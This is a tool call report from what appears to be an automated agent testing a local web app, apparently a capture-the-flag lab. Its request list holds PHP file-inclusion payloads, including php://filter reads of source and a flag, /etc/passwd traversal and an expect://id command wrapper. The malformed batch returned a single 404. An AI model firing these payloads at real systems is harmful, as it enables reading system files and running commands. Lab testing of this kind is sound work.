# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-15
- **Identifier**: stream_wrapper_file_exists_int
- **Call ID**: 3IfpN3sjFwznmvJ3y8Pm3LJzgRh

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32798
concurrent: 10
delay-seconds: 0
https: "no"
max-body-size: 512
method: GET
paths: \n/post.php?id=php://filter/read=convert.base64-encode/resource=EternalBlue\n/post.php?id=php://filter/resource=EternalBlue\n/post.php?id=php://filter/convert.base64-encode/resource=../flag\n/post.php?id=php://filter/convert.base64-encode/resource=/etc/passwd\n/post.php?id=file:///etc/passwd\n/post.php?id=file:///var/www/html/posts/EternalBlue.php\n/post.php?id=/etc/passwd\n/post.php?id=./../../etc/passwd\n/post.php?id=php://stdin\n/post.php?id=php://memory\n/post.php?id=php://temp\n/post.php?id=zip://php://filter/read=convert.base64-encode/resource=EternalBlue\n/post.php?id=phar://EternalBlue\n/post.php?id=data://text/plain,hello\n/post.php?id=expect://id\n/post.php?id=ssh2.exec:echo+hello\n/post.php?id=ogg://audio_event\n/post.php?id=netdoc:///etc/passwd\n
redirect-times: 0
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 1
[info] Concurrency: 10, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [1/1] \n/post.php?id=php://filter/read=convert.base64-encode/resource=EternalBlue\n/post.php?id=php://filter/resource=EternalBlue\n/post.php?id=php://filter/convert.base64-encode/resource=../flag\n/post.php?id=php://filter/convert.base64-encode/resource=/etc/passwd\n/post.php?id=file:///etc/passwd\n/post.php?id=file:///var/www/html/posts/EternalBlue.php\n/post.php?id=/etc/passwd\n/post.php?id=./../../etc/passwd\n/post.php?id=php://stdin\n/post.php?id=php://memory\n/post.php?id=php://temp\n/post.php?id=zip://php://filter/read=convert.base64-encode/resource=EternalBlue\n/post.php?id=phar://EternalBlue\n/post.php?id=data://text/plain,hello\n/post.php?id=expect://id\n/post.php?id=ssh2.exec:echo+hello\n/post.php?id=ogg://audio_event\n/post.php?id=netdoc:///etc/passwd\n -> Status: 404, Size: 274 bytes
[info] === Batch Request Summary ===
[info] Total: 1, Success: 1, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-2114773831.txt
[info] === Batch HTTP Request Results ===
Total Requests: 1
Successful: 1
Filtered: 0
Errors: 0

--- Request #1 ---
Path: \n/post.php?id=php://filter/read=convert.base64-encode/resource=EternalBlue\n/post.php?id=php://filter/resource=EternalBlue\n/post.php?id=php://filter/convert.base64-encode/resource=../flag\n/post.php?id=php://filter/convert.base64-encode/resource=/etc/passwd\n/post.php?id=file:///etc/passwd\n/post.php?id=file:///var/www/html/posts/EternalBlue.php\n/post.php?id=/etc/passwd\n/post.php?id=./../../etc/passwd\n/post.php?id=php://stdin\n/post.php?id=php://memory\n/post.php?id=php://temp\n/post.php?id=zip://php://filter/read=convert.base64-encode/resource=EternalBlue\n/post.php?id=phar://EternalBlue\n/post.php?id=data://text/plain,hello\n/post.php?id=expect://id\n/post.php?id=ssh2.exec:echo+hello\n/post.php?id=ogg://audio_event\n/post.php?id=netdoc:///etc/passwd\n
Status: 404
Size: 274 bytes
HTTPS: false
Response:
HTTP/1.1 404 Not Found
Date: Thu, 03 Dec 2026 08:37:14 GMT
Server: Apache/2.4.54 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 274

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL was not found on this server.</p>
<hr>
<address>Apache/2.4.54 (Debian) Server at 127.0.0.1 Port 32798</address>
</body></html>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 1      \n/post.php?id=php://filter/read=convert.base...   404      274       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
